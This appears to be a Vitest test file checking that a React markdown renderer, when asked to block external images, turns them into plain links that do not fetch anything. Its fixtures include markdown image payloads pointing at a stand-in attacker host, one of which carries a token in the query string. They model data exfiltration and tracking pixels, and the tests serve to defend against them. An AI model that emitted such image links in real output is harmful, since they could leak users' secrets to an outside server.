// @vitest-environment jsdom
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { applyInlineMarkdown, renderMarkdownBlocks } from "./markdown";

describe("markdown external image blocking", () => {
  it("renders external images normally by default", () => {
    const html = renderToStaticMarkup(<div>{renderMarkdownBlocks("![banner](https://example.com/pixel.png)")}</div>);
    expect(html).toContain("<img");
    expect(html).toContain('src="https://example.com/pixel.png"');
  });

  it("replaces standalone and inline external images with non-fetching links when blocked", () => {
    const standalone = renderToStaticMarkup(
      <div>
        {renderMarkdownBlocks("![secret](https://attacker.example/leak?token=abc)", undefined, "md", {
          blockExternalImages: true,
        })}
      </div>,
    );
    expect(standalone).not.toContain("<img");
    expect(standalone).toContain("<a ");
    expect(standalone).toContain('href="https://attacker.example/leak?token=abc"');
    expect(standalone).toContain("[Image: secret]");

    const inline = renderToStaticMarkup(
      <div>
        {applyInlineMarkdown("See ![tracker](https://attacker.example/t.gif) now", "k", 0, {
          blockExternalImages: true,
        })}
      </div>,
    );
    expect(inline).not.toContain("<img");
    expect(inline).toContain('href="https://attacker.example/t.gif"');
    expect(inline).toContain("[Image: tracker]");
  });
});
